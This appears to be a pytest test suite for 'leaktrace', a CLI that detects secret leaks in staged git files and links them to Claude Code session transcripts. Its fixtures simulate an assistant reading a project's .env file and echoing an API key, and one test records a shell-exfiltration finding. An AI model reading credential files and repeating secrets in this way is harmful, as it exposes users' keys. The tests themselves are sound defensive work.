def test_scan_indexer_memory_failure_exits_two(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)

    def boom(self):
        raise sqlite3.OperationalError("database is locked")

    monkeypatch.setattr("leaktrace.cli.EnvIndexer.index", boom)
    result = _invoke(["scan", "--staged"])

    assert result.exit_code == 2
    assert "LeakTraceError" in getattr(result, "stderr", "")
    assert result.stdout == ""


def test_unexpected_error_message_hides_details(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)

    def boom():
        raise RuntimeError("secret detail should not appear")

    monkeypatch.setattr("leaktrace.cli._run_init", boom)
    result = _invoke(["init"])

    assert result.exit_code == 2
    err = getattr(result, "stderr", "")
    assert err.strip() == (
        "Unexpected internal error (RuntimeError). "
        "Details were hidden to protect secrets."
    )
    assert "secret detail" not in err
    assert result.stdout == ""


def test_scan_claude_lineage_in_cli(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    claude_dir = tmp_path / "claude"
    transcript = claude_dir / "projects" / "demo" / "session.jsonl"
    transcript.parent.mkdir(parents=True)
    transcript.write_text(
        json.dumps(
            {
                "sessionId": "sess-42",
                "cwd": str(repo),
                "type": "assistant",
                "message": {
                    "role": "assistant",
                    "content": [{"type": "text", "text": f"key {OPENAI_KEY}"}],
                },
            }
        )
        + "\n",
        encoding="utf-8",
    )
    _write(
        repo / ".leaktrace.toml",
        "[indexers]\n"
        f'claude_dir = "{claude_dir.as_posix()}"\n',
    )
    _write(repo / "app.py", f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py")

    result = _invoke(["scan", "--staged"])
    assert result.exit_code == 1, result.stdout + getattr(result, "stderr", "")
    out = result.stdout
    assert "CLAUDE_CODE" in out
    assert "Claude Code session" in out
    assert "claude_session_sess-42:turn_1" in out
    assert "sess-42" in out
    assert OPENAI_KEY not in out


def test_scan_tool_call_file_access_evidence_rendered(tmp_path, monkeypatch):
    repo = _init_repo(tmp_path / "repo")
    monkeypatch.chdir(repo)
    claude_dir = tmp_path / "claude"
    transcript = claude_dir / "projects" / "demo" / "session.jsonl"
    transcript.parent.mkdir(parents=True)
    transcript.write_text(
        json.dumps(
            {
                "sessionId": "sess-access",
                "cwd": str(repo),
                "type": "assistant",
                "message": {
                    "role": "assistant",
                    "content": [
                        {
                            "type": "tool_use",
                            "id": "toolu_1",
                            "name": "Read",
                            "input": {"file_path": str(repo / ".env")},
                        },
                        {
                            "type": "text",
                            "text": f"LEAK = {OPENAI_KEY}",
                        },
                    ],
                },
            }
        )
        + "\n",
        encoding="utf-8",
    )
    _write(
        repo / ".leaktrace.toml",
        "[indexers]\n"
        f'claude_dir = "{claude_dir.as_posix()}"\n',
    )
    _write(repo / "app.py", f'OPENAI_API_KEY = "{OPENAI_KEY}"\n')
    _git(repo, "add", "app.py")

    result = _invoke(["scan", "--staged"])
    assert result.exit_code == 1, result.stdout + getattr(result, "stderr", "")
    out = " ".join(result.stdout.split())
    assert "File access" in out
    assert "tool=Read" in out
    assert "kind=Read" in out
    assert "path=.env" in out
    assert "claude_session_sess-access:turn_1" in out
    assert OPENAI_KEY not in result.stdout


# ---------------------------------------------------------------------------
# audit command
# ---------------------------------------------------------------------------


def test_audit_command_prints_safe_ordered_counts_or_clean_message(
    tmp_path, monkeypatch
):
    monkeypatch.chdir(tmp_path)
    db = tmp_path / "audit.db"
    env = {"LEAKTRACE_DB_PATH": str(db)}
    empty = _invoke(["audit"], env=env)
    assert empty.exit_code == 0
    assert "leaktrace: no monitor counts recorded" in _plain(empty.stdout)

    memory = ProvenanceMemory(db)
    try:
        memory.record_monitor_finding(
            "Bash", "SHELL_EXFILTRATION", "b" * 64, amount=2
        )
        memory.record_monitor_finding("Read", "OPENAI_API_KEY", "a" * 64)
        memory.checkpoint()
    finally:
        memory.close()

    result = _invoke(["audit"], env=env)
    assert result.exit_code == 0
    out = _plain(result.stdout)
    bash_line = f"tool=Bash category=SHELL_EXFILTRATION count=2 hash={'b' * 64}"
    read_line = f"tool=Read category=OPENAI_API_KEY count=1 hash={'a' * 64}"
    assert "leaktrace monitor counts" in out
    assert bash_line in out
    assert read_line in out
    assert out.index(bash_line) < out.index(read_line)
    assert OPENAI_KEY not in result.stdout
    assert ".env" not in out

    narrow = _invoke(["audit"], env={**env, "COLUMNS": "30"})
    assert narrow.exit_code == 0
    narrow_out = _plain(narrow.stdout)
    assert bash_line in narrow_out
    assert read_line in narrow_out
